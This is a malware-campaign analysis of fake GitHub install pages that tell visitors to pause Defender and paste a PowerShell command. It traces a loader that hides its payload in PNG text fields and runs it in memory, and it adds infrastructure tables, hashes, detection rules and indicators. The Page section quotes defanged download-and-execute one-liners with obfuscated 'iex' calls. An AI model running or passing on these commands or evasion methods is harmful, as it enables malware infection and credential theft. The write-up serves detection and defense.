# Fake "Verified by GitHub" Install Pages Tell Visitors to Pause Defender and Paste a PowerShell Command

Category: infrastructure-setup-patterns  
Published: 2026-12-26  
Write-up: https://github.com/scoope3/groundwork/tree/main/cases/fake-github-install-pages

A GitHub project offers a design program, a game cheat or a Windows activator, and its README has one button. The button leads to a page that calls itself verified, asks you to pause your virus protection, and gives you one line to paste into PowerShell. That line plays an installation on the screen while it takes hidden code out of a picture and runs it in memory. At the end you see an error message, and nothing was installed that you asked for.

I read 35 of these repositories on 2026-12-26. The script hosts I tried gave me no script that day. The public records of urlscan.io hold 31 of the scripts, the newest from 2026-12-24, and I read those as text and did not run them. The program they start was not in those records, so what it does is not known.

![hand\-drawn diagram from a github readme to an install page\, a script host and nine numbered steps on the visitor\'s computer](images/9942e29d4f32.png)

*The attack from the README to memory\, as the pages and the first stored script describe it\. Nothing was run*

## The lure

The 35 repositories were created between 2026-08-19 and 2026-12-09, each on its own account. The names cover paid design programs and game cheats, and also harmless subjects such as a recipe planner. The README is long and tidy, and near the top stands a picture of a button.

![github readme for a design program with a large powershell instruction button marked in red](images/4da6460814c4.png)

*The README of one repository on 2026\-12\-26\, cropped\. The red box marks the button that opens the install page*

In 33 of the 35 READMEs there is no command, so a scanner that looks for one finds nothing. The other two print a command and also advise you to turn off real-time protection.

## The page

The button opens a page on `github.io`. In the page file nearly everything is encoded: numbered pieces of text sit in hidden elements, and a short script joins them, decodes them with a key and writes the finished page over the empty one. A search through the file finds neither the command nor the host.

On 10 of the 35 repositories the decoded page is an install page. The same kind of page also stood on five hosts of its own, one after the other, and urlscan.io took pictures of it there. This one was on `activation-full[.]cc`.

![install page with a verified badge\, advice to pause real\-time protection and a powershell command\, each marked](images/8596251d4450.png)

*A public scan of activation\-full\[\.\]cc on 2026\-12\-12\. \(1\) The false badge\. \(2\) Pause the protection\. \(3\) The command\. Do not open the address in the picture*

The badge, the 354 commits and the two releases are plain text, and GitHub verifies no pages like this. On the `github.io` pages the badge even reads "Verified by GitHub". The advice to pause Defender comes before the command, so whoever follows it has switched off the protection that could have stopped the script.

The command has two halves:

```
irm "hxxps://activation-gate[.]sbs/update/full" | &(gcm i*x)
```

`irm` downloads a text. `gcm i*x` looks up the PowerShell command `iex` without writing its name, and `iex` runs the text as code.

That command stood on the later page. The 10 repositories whose own page shows a command name five script hosts:

| Host in the command | Repositories | PowerShell command |
|---|---|---|
| `chilymove[.]net` | 3 | `(irm '...')` followed by `&('i'+'e'+'x')` |
| `key-gateway[.]cc` | 3 | `iex(irm '...')` |
| `license-gateway[.]cc` | 2 | `irm "..."` followed by `&(gcm i*x)` |
| `activation-pro[.]cc` | 1 | `iex(irm '...')` |
| `hidread[.]net` | 1 | `(irm '...')` followed by `&('i'+'e'+'x')` |

All three forms do the same, and `iex(irm '...')` is the plain one, with the word `iex` written out. One of the `chilymove[.]net` pages and the `hidread[.]net` page also name `activation-full[.]cc`, in their command for the older command prompt. The two READMEs that print a command use the plain form with `activation-gateway[.]cc`.

## The script

The 31 stored scripts date from 2026-11-11 to 2026-12-24 and come from 21 hosts. I opened the first one down to its readable form, and the steps below are from that script.

It starts with a show. Made-up status lines and a progress bar run down the window with random pauses, and the name of the computer and the user appear among them. After that the script downloads a picture from its own host.

A PNG picture is a chain of blocks, and some of them, named `tEXt`, may carry plain text such as a title or an author. A picture viewer ignores them. The script walks through the picture block by block and collects those text fields until it reaches the last block, `IEND`.

![code editor with a powershell loop that reads a png picture block by block\, the text field test marked](images/e574dcc42dad.png)

*Lines 28 to 45 of the first stored script\, opened to readable text\. The red bar marks the test for the text fields of the picture\. Bar and note added*

The fields hold numbered pieces of two things. One set, joined together, is an encoded program. The other set is source code in C#. Windows PowerShell can compile such code itself with the command `Add-Type`, and the script uses that to build a small class with a new random name on your computer.

![code editor with powershell lines that name\, compile and call a class\, the compile line marked](images/d65dee619e87.png)

*Lines 60 to 67 of the same script\. The red bar marks the line that compiles the C\# code\. Bar and note added*

The script then calls the new class and hands it the decoded program, which stays in memory. The script itself saves no file, so a search of the disk for a downloaded program would probably find nothing. The last thing on the screen is an error message.

All 31 scripts read the text fields of a picture up to `IEND`, and no two of them are the same file. The 26 up to 2026-12-16 use `Add-Type` for the last step. In the five from 2026-12-18 on, that command is gone. They put the code together in memory with the .NET classes for dynamic assemblies and call Windows functions through `GetDelegateForFunctionPointer`, with names such as `VirtualAlloc` cut into halves. The compiler `csc.exe` has no part in that, so a rule that waits for it misses the newer version.

A second look at a script address soon after the first got a short web page and no script, so each script was probably made for one visitor. That web page is the same file of 214 bytes on 22 script hosts, which makes it a good thing to search for.

## Infrastructure

### Install hosts

The title of the install page is the same on every host, so this search on urlscan.io lists its public scans:

```
page.title:"PowerShell / Installer - Install"
```

On 2026-12-26 it gave 155 public scans on five hosts:

| Install page on | First scan | Last scan |
|---|---|---|
| `activation-gateway[.]cc` | 2026-11-15 | 2026-11-17 |
| `release-activation[.]cc` | 2026-11-20 | 2026-11-23 |
| `private-installer[.]cc` | 2026-11-23 | 2026-11-29 |
| `file-loader[.]cc` | 2026-12-01 | 2026-12-01 |
| `activation-full[.]cc` | 2026-12-01 | 2026-12-12 |

The page looks the same on all of them, and the host in the command changes.

![two crops of the same command box from november and december with a different host marked in each](images/869c0811085a.png)

*The same command box in two public scans\, dates added above\. The red boxes mark the host\. Do not open the addresses in the picture*

### Script hosts

The web page that a second visitor gets leads to the script hosts. This search looks for its SHA-256:

```
hash:f1e735b1481ebdb0cfc80c453eac138839b27e66c5c8f0a4ef381e083474443d
```

It gave 68 scans on 22 hosts, and `cdn[.]gateway-activation[.]cc` from the November pages comes before them:

| Script host | First scan | Last scan |
|---|---|---|
| `cdn[.]gateway-activation[.]cc` | 2026-11-13 | 2026-11-17 |
| `tunnel-activation[.]cc` | 2026-11-20 | 2026-11-23 |
| `activator-tunnel[.]cc` | 2026-11-23 | 2026-11-24 |
| `tunnel-release[.]cc` | 2026-11-26 | 2026-11-27 |
| `tunnel-latest[.]cc` | 2026-11-28 | 2026-12-01 |
| `tunnel-release[.]sbs` | 2026-12-01 | 2026-12-02 |
| `tunnel-gateway[.]sbs` | 2026-12-03 | 2026-12-07 |
| `activation-full[.]sbs` | 2026-12-04 | 2026-12-05 |
| `release-activation[.]sbs` | 2026-12-07 | 2026-12-08 |
| `file-loader[.]sbs` | 2026-12-07 | 2026-12-08 |
| `tunnel-gateway[.]cfd` | 2026-12-08 | 2026-12-10 |
| `tunnel-release[.]lol` | 2026-12-11 | 2026-12-12 |
| `license-gateway[.]sbs` | 2026-12-11 | 2026-12-14 |
| `activation-gate[.]sbs` | 2026-12-12 | 2026-12-14 |
| `tunnel-enable[.]sbs` | 2026-12-14 | 2026-12-16 |
| `keyhole-tunnel[.]sbs` | 2026-12-14 | 2026-12-16 |
| `gwtunnel[.]sbs` | 2026-12-16 | 2026-12-16 |
| `tunnelfiles[.]sbs` | 2026-12-17 | 2026-12-21 |
| `pwload[.]sbs` | 2026-12-18 | 2026-12-18 |
| `key-release[.]sbs` | 2026-12-18 | 2026-12-21 |
| `tunnel-silent[.]sbs` | 2026-12-22 | 2026-12-23 |
| `tunnel-pw[.]sbs` | 2026-12-22 | 2026-12-24 |
| `tunnel-exec[.]sbs` | 2026-12-24 | 2026-12-24 |

The nine hosts scanned between 2026-11-20 and 2026-12-08, before `tunnel-gateway[.]cfd`, stood on one server, `150[.]241[.]66[.]170`. Most of the later ones used addresses that begin with `144[.]31[.]221`. These are days of public scans, so a host can have been in use for longer. No host was seen for more than five days, and a block list that holds only the script hosts is soon out of date.

No public scan shows which pages lead to the hosts after 2026-12-12. The scripts there are of the same make, so the campaign was probably still running on 2026-12-24. The command itself was seen for 11 of the 23 hosts, up to `activation-gate[.]sbs`. The other 12 are tied by the 214-byte page.

### Doors

Many of the scans reached the install page through another host. They show `gerhodd[.]com`, `unlock-tools[.]org`, `unlock-tool[.]cc`, `activation-suite[.]xyz`, `activation-gateway[.]com`, `activator-release[.]xyz` and `release-activator[.]xyz` passing the visitor on. For `private-installer[.]cc` it was nearly always a subdomain of `gerhodd[.]com` with a short random path, such as `delta[.]gerhodd[.]com`.

The page files of the other 25 repositories do the same job. In 24 of them a countdown runs and then opens a host, and one copies a GitHub release page with a download button. They lead to `activation-tunel[.]xyz` (14 repositories), `gerhodd[.]com` (7), `release-activator[.]xyz` (3) and `unlock-tools[.]org` (1). At least four of the 25 pages were not served on 2026-12-26. GitHub is not the only way in, because two addresses under `edgeone[.]dev` also led to `activator-release[.]xyz` in December.

### History

GitHub keeps every earlier version of a page file, and each version can be decoded like the current one. The older versions name three more hosts from before November: `unlocktool[.]click`, `pandoramods[.]top` and `sunnyscript[.]top`.

![hand\-drawn board of hosts named in page files\, hosts that showed the install page and 23 script hosts with dates](images/8bede63b6cdc.png)

*The hosts of this case by role\. Left\: days from commit dates in 16 repositories\. Right\: days of public scans\. The marks give the status on 2026\-12\-26*

The person who makes a commit also sets its date. In 19 of the 35 repositories at least one version is dated before the repository was created or before the host in it was registered, so I left the dates of those 19 out.

Two more accounts with such pages show the changes most clearly. Between 2026-11-05 and 2026-12-09 their page files were changed ten times each, and the second account followed the first within two to seven minutes, probably by script.

![github commit list of an index file with changes from november 9 to december 9\, the last one marked](images/3a8f87eabbaa.png)

*Part of the version list of one page file on GitHub\. The red box marks the change to verify\-node\[\.\]cc\. Account names covered*

The last change, on 2026-12-09, put `verify-node[.]cc` into both files. That is the main host of the case [github-lure-page-hops](../github-lure-page-hops/), where a page asks for a human check before it shows a command. So the same two accounts served first the hosts of this case and then a host of that one. Nine of the 35 accounts also have another repository whose page leads to `bot-protect[.]cc` or `verify-node[.]cc`, and `activation-gateway[.]com`, a host of that case, passed visitors on to the install page here.

### Second branch

Some of the command pages name `chilymove[.]net` or `hidread[.]net`, and their scripts work in another way. The one from `chilymove[.]net` fetches a second script with a token that works once and runs it from memory. The one from `hidread[.]net` saves a program in the temporary folder and starts it in a hidden window. Both hosts stood on one server in November and use the same form of address, so they probably belong together. `giafroge[.]biz` stood on that server too. Two repositories name one of these hosts and `activation-full[.]cc` on the same page, so the pages use both branches.

### Warden

`gerhodd[.]com` is on the list of Warden Stealer servers that Gen Digital published in October 2026. Warden Stealer is a rented program that takes saved passwords, cookies and crypto wallets.

![code editor with a list of defanged hosts\, the line with gerhodd marked](images/b310e6c24cbd.png)

*Lines 120 to 132 of the Warden Stealer list in Gen Digital\'s public repository\, shown in an editor\. The red bar is added*

The entry names a host and proves nothing about the program behind these pages. Two more reports point the same way without settling it. On 2026-12-02 Cynet described pasted commands that lead to Warden, and the November form there has the same 45 second limit and the same `&('i'+'e'+'x')` as the `chilymove[.]net` and `hidread[.]net` commands here. The GitHub user R3DPL4N3 took apart a similar repository in November (regcool-enhancer-analyse), and its page led to three of the hosts in this case. That write-up names no family.

### Status

Most of the hosts are off. A hold in a registration record means that the registrar or the registry has taken the name out of the DNS, so it leads nowhere.

![text editor with registration records of seven hosts\, the line of activation\-tunel with a server hold marked](images/9ec1fb985817.png)

*Seven registration records looked up on 2026\-12\-26\, one per line\, shown in an editor\. The red bar marks a hold by the registry\. Bar and note added*

On 2026-12-26 a hold stood on `activation-tunel[.]xyz`, `release-activator[.]xyz`, `activator-release[.]xyz`, `key-gateway[.]cc`, `activation-pro[.]cc`, `activation-gateway[.]cc`, `chilymove[.]net`, `giafroge[.]biz`, `unlocktool[.]click`, `pandoramods[.]top`, `release-activation[.]cc`, `private-installer[.]cc`, `file-loader[.]cc`, `activation-suite[.]xyz`, `unlock-tool[.]cc` and 19 of the 23 script hosts in the table. `gerhodd[.]com`, `activation-full[.]cc`, `license-gateway[.]cc`, `hidread[.]net`, `gateway-activation[.]cc`, `pwload[.]sbs`, `tunnel-pw[.]sbs` and `tunnel-silent[.]sbs` were still registered without one. The last two were first seen on 2026-12-22, so treat them as working. For `sunnyscript[.]top` and `unlock-tools[.]org` the registry gave no answer.

I tried six older script addresses in a sandbox that day, and none of the three `.sbs` hosts just named. Four of the names had no address, `license-gateway[.]cc` refused with an error page, and one try gave no usable result. The lure pages I loaded were mostly still up, and a new host needs only one more commit.

### Reach

There is no count of victims. 15 of the 35 repositories have 40 stars or more, which can be bought or faked, and GitHub shows page views only to the owner. The search `domain:gerhodd[.]com`, and the same for the other hosts, turned up 19 more GitHub accounts whose pages led to them, and 17 of those accounts were gone on 2026-12-26.

At least 16 of the 35 accounts have older projects of another kind, such as course work and small websites. That fits accounts taken over from their owners, so treat an owner as a possible victim.

## Recap

1. A README shows one button and usually no command.
2. The button opens an encoded page, which shows a command or passes you on to the install page.
3. The page claims to be verified and asks you to pause real-time protection.
4. You paste one line, and it downloads a script and runs it.
5. The script plays an installation and downloads a picture from the same host.
6. It takes C# code and an encoded program out of the text fields of the picture.
7. It compiles the code on your computer, or since 2026-12-18 builds it in memory, then runs the program and shows an error.

## Detection

These rows rest on reading the pages and the 31 stored scripts, and none was tested on recorded events of the attack. A long script is split over several events 4104 with one `ScriptBlockId`, so join them before a search.

### Endpoint artifacts

| Log | Event ID | Field | Value |
|---|---|---|---|
| PowerShell Operational, script block logging on | 4104 | `ScriptBlockText` | `tEXt`, `IEND` and `Add-Type` in one script, up to 2026-12-16 |
| PowerShell Operational, script block logging on | 4104 | `ScriptBlockText` | `tEXt`, `IEND`, `GetDelegateForFunctionPointer` and `DefineDynamicAssembly` in one script, since 2026-12-18 |
| PowerShell Operational, script block logging on | 4104 | `ScriptBlockText` | `irm` followed by `&(gcm i*x)` or `&('i'+'e'+'x')` |
| PowerShell Operational, script block logging on | 4104 | `ScriptBlockText` | `iex(irm '` with one of the paths in the proxy row. Honest installers use `iex(irm` too, so it needs the path |
| Sysmon, or Security with command lines on | 1 or 4688 | `CommandLine` | `powershell -NoProfile -ExecutionPolicy Bypass -Command` with `irm` and one of the paths. A command pasted into an open PowerShell window leaves no such event |
| Sysmon, or Security | 1 or 4688 | `ParentImage` and `Image`, or `ParentProcessName` and `NewProcessName` | `powershell.exe` starting `csc.exe` within a minute of a request in the proxy row, up to 2026-12-16. Honest scripts use `Add-Type` too, and PowerShell 7 compiles without `csc.exe` |
| Defender Operational | 5001 | none, the event itself | Real-time protection switched off shortly before one of the rows above |

### Network artifacts

| Log | Event ID | Field | Value |
|---|---|---|---|
| Web proxy that reads encrypted traffic | none | URL | `/update/files`, `/update/latest`, `/update/v1`, `/update/v2`, `/update/v3`, `/update/full`, `/update/version`, `/update/release`, `/update/install`, `/update/setup`, `/update/activator`, `/update/ps-release`, `/update/ps-script`, `/update/ps-activator`, `/hex/activation`, `/hex/ps-script`, `/latest/ps` or `/installation/powershell-activator` |
| Web proxy that reads encrypted traffic | none | URL | A PNG under `/i/` on the host that served one of these paths |
| Sysmon | 22 | `Image`, `QueryName` | `powershell.exe` asking for a host listed under Indicators or a subdomain of it |

### Repository artifacts

| Where | What to match |
|---|---|
| README | No command, and a button that links to the `github.io` page of the same account |
| Page file, after decoding | `PowerShell / Installer - Install` as the title, or the words `Verified by GitHub` |
| Page file, after decoding | A host listed under Indicators |

### Sigma rules

PowerShell Script Downloads Data and Names PNG Text Fields, experimental, for the first two endpoint rows.

```yaml
title: PowerShell Script Downloads Data and Names PNG Text Fields
id: 159a7a01-4282-439b-8744-ee0ea8851e8e
status: experimental
description: |
    A script block downloads data and names the text field and the end mark of the PNG picture format, as code does that reads such fields.
    In the one script of the case that was read in full, the text fields held an encoded program and source code.
author: LOLHub
date: 2026-12-27
license: CC-BY-4.0
tags:
    - attack.execution
    - attack.stealth
    - attack.t1059.001
    - attack.t1027.009
    - lolhub.pages-detour
    - groundwork.fake-github-install-pages
logsource:
    product: windows
    category: ps_script
    definition: PowerShell script block logging must be switched on (event 4104)
detection:
    selection_text:
        ScriptBlockText|re: '["'']tEXt["'']'
    selection_end:
        ScriptBlockText|re|i: '["'']IEND["'']'
    selection_download:
        ScriptBlockText|re|i: '\.DownloadData\(|\b(irm|iwr|Invoke-RestMethod|Invoke-WebRequest)\b'
    condition: all of selection_*
falsepositives:
    - Picture tools that download a PNG file and read its description
level: high
```

## Defense

**If you pasted the line**

- Take the computer off the network and turn real-time protection back on.
- From another device, change the passwords saved in your browsers and sign out of all sessions. Move crypto funds to a new wallet.
- Set the computer up again. The program ran in memory and is not known, so there is no list of files to remove, and the error message does not mean that it failed.

**For defenders**

- Block the hosts in the indicator list with their subdomains. `gerhodd[.]com` and `activation-full[.]cc` lasted longer than the script hosts and were still registered on 2026-12-26.
- Switch on script block logging, and manage Defender centrally with tamper protection, so that people cannot pause it because a page says so.
- Tell people that GitHub puts no badge like this on a page, and that an installer which asks for the protection to be paused first is a warning sign.

**If you own one of these repositories**

- Change your GitHub password, turn on two-factor sign-in, and remove access tokens, SSH keys and apps you do not know. Then delete the repository and check your other projects for a changed `index.html`.

## Scripts

These are the 31 stored scripts. Every one is a different file, so the hashes help only to match old finds.

| Day | Host | SHA-256 |
|---|---|---|
| 2026-11-11 | `activation-pro[.]cc` | `00942be69e8f9ed89f3a9f2f18d42a398fb9a3ab0f4050622a8fd5dd0708e25f` |
| 2026-11-12 | `activation-pro[.]cc` | `29e7be674284d6a396ed0f2f8f251c1b61520702ad55d4e54be5c9aea9a8d89f` |
| 2026-11-13 | `cdn[.]gateway-activation[.]cc` | `90f0b74fe9ef4141cfb90a6ae5df06e33c20f54432981ad38c74f38b7dcde4cf` |
| 2026-11-15 | `cdn[.]gateway-activation[.]cc` | `77fabaf55a80d5168dd3214f00fb26b67b1a10cf7be6a63702f38df7f649b597` |
| 2026-11-17 | `cdn[.]gateway-activation[.]cc` | `ea3f5ecaf0a6212e3a1eb41dcc33a9c63be4894f1f9013211490e59033e056bb` |
| 2026-11-21 | `tunnel-activation[.]cc` | `6f7cb173825b3b10e3a00351b790ad18341a2f789052379ad574657127bee9f3` |
| 2026-11-21 | `tunnel-activation[.]cc` | `d45b85eba1133980fdbca7233bd6976ade900477f127799c59cce2b3fbc88535` |
| 2026-11-22 | `tunnel-activation[.]cc` | `9d4ca23fd24b92f15a0683f857ead103fa80e5e0d58f9d3fa6d6cdd675a01772` |
| 2026-11-23 | `activator-tunnel[.]cc` | `cee9d97bd4ec61c3179ac697086a0ed798db2707eb1e77c38f4c8d817608a347` |
| 2026-11-27 | `tunnel-release[.]cc` | `a83c154953d943893c9fdc4afc42edc58b3768fb82a5725511dd5000ef940605` |
| 2026-11-28 | `tunnel-latest[.]cc` | `cfe6d6cdc1058607899e230737cf0bc222fe18c376594e39daf01021c13b6a95` |
| 2026-12-01 | `tunnel-release[.]sbs` | `48425ecce85648f06a29e408cb3b019dafcef5d91fd9f4706483f3668b0b8d1f` |
| 2026-12-04 | `activation-full[.]sbs` | `81bd0b03ce3781f8f0c4da1c1060d0e3ea7d9871552bbb22b669c20dcc247174` |
| 2026-12-04 | `tunnel-gateway[.]sbs` | `6fab07856cc18f3ccc9f928751aa566a0a2637d4f4e4cbb9d6f324c4c84fc522` |
| 2026-12-07 | `file-loader[.]sbs` | `0e7e1409ae562dcceb3da2e1480de8799faf818f0a92766b0faf1f519534dc02` |
| 2026-12-07 | `release-activation[.]sbs` | `83bd322bc6d05d67ebaaa0966dba073f8403cb56752d00c78b1822062805406c` |
| 2026-12-08 | `tunnel-gateway[.]cfd` | `12902d7814076e8d0c2a26dbb69d3e3efa03edf2f045012e3ef584ab9b181d49` |
| 2026-12-09 | `tunnel-gateway[.]cfd` | `19efc4b79b6fc30f71dfca2a17ba8c29fdb2649c921dd9395f53dfdaf02031b9` |
| 2026-12-11 | `license-gateway[.]sbs` | `37c22297043998d43c9d0045b9cf9a44fb0d7f50d0aea6698061b928b1f0442b` |
| 2026-12-11 | `tunnel-release[.]lol` | `3ba82bfda151a5961b266f57462fadb527a91b2b93ae1833b4ecfe78757e6ec3` |
| 2026-12-12 | `activation-gate[.]sbs` | `d9b4889e9cbf78dd2c86683514823f432632e4a8fdf1720016b298bebde37c27` |
| 2026-12-13 | `activation-gate[.]sbs` | `d91080356fd7df86ed221e751e9add499db06522c635b73bdca652adf7184294` |
| 2026-12-14 | `keyhole-tunnel[.]sbs` | `afeb1951a03716cd7c4fc66c15fdb0b44c43db7a73573e8197dd21814caff598` |
| 2026-12-14 | `tunnel-enable[.]sbs` | `8df343c31d6a650b3e5dbcbff190855a652c78a5e89242530f58ffd152f9033d` |
| 2026-12-15 | `tunnel-enable[.]sbs` | `93fd688d1605d155d2d6df05ba8703aca08a6560107d29fb0e3db849eedb02e5` |
| 2026-12-16 | `tunnel-enable[.]sbs` | `aeb0f50daed26de4288898006dc54b58d17152e712f3f5296c959472a74642e9` |
| 2026-12-18 | `key-release[.]sbs` | `553e38bd370650f43c2099c7eade78c4663a22850702dd17183624484f937e4b` |
| 2026-12-21 | `key-release[.]sbs` | `bcaa7cb879167cb585d6f25ce339a143ea95aa316e51d237dbbbf5676bacc60f` |
| 2026-12-22 | `tunnel-pw[.]sbs` | `4cafd46e2d15ce0115b5195fa61858eaf6cb250ac96b7a79512f97d1c61b4afe` |
| 2026-12-22 | `tunnel-silent[.]sbs` | `285730b3844337aeac0a16cf46a6ce6a7395d4e57a756b02f865dea062f97708` |
| 2026-12-24 | `tunnel-exec[.]sbs` | `3d0c9ed62eca7d997954eb3f7a688655e24384c13fcc1686cace17b9dae05e2f` |

## Unknowns

The hidden program is the biggest gap. None of the pictures is in the public records and the hosts I tried no longer give them out, so I can't say what it does or whether it is Warden Stealer. I don't know either whether every door leads to the same program.

Nothing here shows who runs the pages. The early commit dates have no explanation yet. The list of repositories is not complete, because it holds only pages that could be decoded, and the host on a page can change with any commit.

## Notes

- Script hosts are the ones a command downloads from. Forwarding hosts pass a visitor on, and the five install hosts showed the install page themselves.
- `unlocktool[.]click`, `pandoramods[.]top` and `sunnyscript[.]top` are named in older page files only. What they did was not checked.
- The `linked_to` column of `indicators.csv` gives the host each page led to on 2026-12-26 UTC. It is empty for the three repositories whose README does not link to their own page.
- `gerhodd[.]com` was read in Gen Digital's list. Whether it works as a Warden server was not tested.
- Subdomains have rows of their own where a page named them.

## Indicators

You can find all 90 indicators for this case in [indicators.csv](indicators.csv).

| Indicator | Type | Role |
| --- | --- | --- |
| `gerhodd[.]com` | domain | lure page download host \| command-and-control host (third-party report) |
| `activation-full[.]cc` | domain | loader script host \| lure page download host |
| `activation-pro[.]cc` | domain | loader script host \| lure page download host |
| `chilymove[.]net` | domain | loader script host \| lure page download host |
| `hidread[.]net` | domain | loader script host \| lure page download host |
| `key-gateway[.]cc` | domain | loader script host \| lure page download host |
| `license-gateway[.]cc` | domain | loader script host \| lure page download host |
| `activation-tunel[.]xyz` | domain | lure page download host |
| `byte13[.]activation-tunel[.]xyz` | domain | lure page download host |
| `orion[.]activation-tunel[.]xyz` | domain | lure page download host |
| `stack[.]activation-tunel[.]xyz` | domain | lure page download host |
| `win[.]activation-tunel[.]xyz` | domain | lure page download host |
| `delta89[.]gerhodd[.]com` | domain | lure page download host |
| `prime[.]gerhodd[.]com` | domain | lure page download host |
| `prime87[.]gerhodd[.]com` | domain | lure page download host |
| `solar[.]gerhodd[.]com` | domain | lure page download host |
| `vega[.]gerhodd[.]com` | domain | lure page download host |
| `win[.]gerhodd[.]com` | domain | lure page download host |
| `release-activator[.]xyz` | domain | lure page download host |
| `unlock-tools[.]org` | domain | lure page download host |
| `activator-release[.]xyz` | domain | lure page download host |
| `giafroge[.]biz` | domain | lure page download host |
| `unlocktool[.]click` | domain | lure page download host |
| `pandoramods[.]top` | domain | lure page download host |
| `sunnyscript[.]top` | domain | lure page download host |
| `release-activation[.]cc` | domain | lure page download host |
| `private-installer[.]cc` | domain | lure page download host |
| `file-loader[.]cc` | domain | lure page download host |
| `activation-suite[.]xyz` | domain | lure page download host |
| `unlock-tool[.]cc` | domain | lure page download host |
| `cdn[.]gateway-activation[.]cc` | domain | loader script host |
| `tunnel-release[.]sbs` | domain | loader script host |
| `tunnel-gateway[.]sbs` | domain | loader script host |
| `file-loader[.]sbs` | domain | loader script host |
| `tunnel-gateway[.]cfd` | domain | loader script host |
| `tunnel-release[.]lol` | domain | loader script host |
| `activation-gate[.]sbs` | domain | loader script host |
| `tunnel-activation[.]cc` | domain | loader script host |
| `activator-tunnel[.]cc` | domain | loader script host |
| `tunnel-release[.]cc` | domain | loader script host |
| `tunnel-latest[.]cc` | domain | loader script host |
| `activation-full[.]sbs` | domain | loader script host |
| `release-activation[.]sbs` | domain | loader script host |
| `license-gateway[.]sbs` | domain | loader script host |
| `tunnel-enable[.]sbs` | domain | loader script host |
| `keyhole-tunnel[.]sbs` | domain | loader script host |
| `gwtunnel[.]sbs` | domain | loader script host |
| `tunnelfiles[.]sbs` | domain | loader script host |
| `pwload[.]sbs` | domain | loader script host |
| `key-release[.]sbs` | domain | loader script host |
| `tunnel-pw[.]sbs` | domain | loader script host |
| `tunnel-silent[.]sbs` | domain | loader script host |
| `tunnel-exec[.]sbs` | domain | loader script host |
| `silent-tunnel[.]sbs` | domain | loader script host |
| `tunnel-patch[.]sbs` | domain | loader script host |
| `71chili/logseq-novara-knowledge-vault` | GitHub repository | lure repository |
| `A188-ux/warframe-solvian` | GitHub repository | lure repository |
| `AnjaliShaw12/darktable-merlorin` | GitHub repository | lure repository |
| `Atharv919697/skill-forge` | GitHub repository | lure repository |
| `Divyanshu1969/filmora-license-short-video-studio` | GitHub repository | lure repository |
| `Ecleanhue/terraria-coop-free-boss-rush` | GitHub repository | lure repository |
| `Evans-Lusungu/supabase-guide-first-app-backend` | GitHub repository | lure repository |
| `Liligeometry/valorant-falan` | GitHub repository | lure repository |
| `MoonXd2/cookdiary` | GitHub repository | lure repository |
| `Redostart/valheim-server-startup-remedy` | GitHub repository | lure repository |
| `Samywilsonh/autodesk-cfd-desktop` | GitHub repository | lure repository |
| `SwagatikaD/freecad-orvorin` | GitHub repository | lure repository |
| `Teja2260/pc-inspector-file-recovery` | GitHub repository | lure repository |
| `apollen27983/torch-forge` | GitHub repository | lure repository |
| `bientoel-ctrl/substance-3d-painter-tacelan` | GitHub repository | lure repository |
| `burakalakesh/silver-rpg-archive` | GitHub repository | lure repository |
| `enrickvv/valheim-coop-ledelan` | GitHub repository | lure repository |
| `king68-hub/warzone-aimbot-esp-tracker` | GitHub repository | lure repository |
| `kirtiiii14-oss/dlss-swap` | GitHub repository | lure repository |
| `mahirajmeri10-lab/Mistfall-Sovereign-Protocol` | GitHub repository | lure repository |
| `malihaafzal927droid/wardogs-assistent-cheat` | GitHub repository | lure repository |
| `mdfaisalamanullah/r-e-p-o-bepinex-host-mod-menu-nodemar` | GitHub repository | lure repository |
| `mindspaceapp/team-fortress-2-kalelan` | GitHub repository | lure repository |
| `mobilelegendsak47-sketch/xeno-bootstrapper-v1-60-direct-desktop-tabalan` | GitHub repository | lure repository |
| `ndvuuuu/antfs-wire-go` | GitHub repository | lure repository |
| `nicorodx/xeno-roblox-desktop-enhancer` | GitHub repository | lure repository |
| `openartem2000-dev/windows-activation-automation` | GitHub repository | lure repository |
| `peradmagroup/HitFilm-VFX-Workflow-Guide` | GitHub repository | lure repository |
| `seinz100754-eng/vt-warden` | GitHub repository | lure repository |
| `shelot2004/Ear-Training-Companion` | GitHub repository | lure repository |
| `suryaprakashreddy9696/deadlock-aimbot-esp` | GitHub repository | lure repository |
| `towojma123/Xara-Designer-Pro-Vector-Suite` | GitHub repository | lure repository |
| `usa4400/cookdiary` | GitHub repository | lure repository |
| `vccodemaster8835/learning-play-framework` | GitHub repository | lure repository |
| `yukifitia-ui/youtube-userscript-focus-mode` | GitHub repository | lure repository |
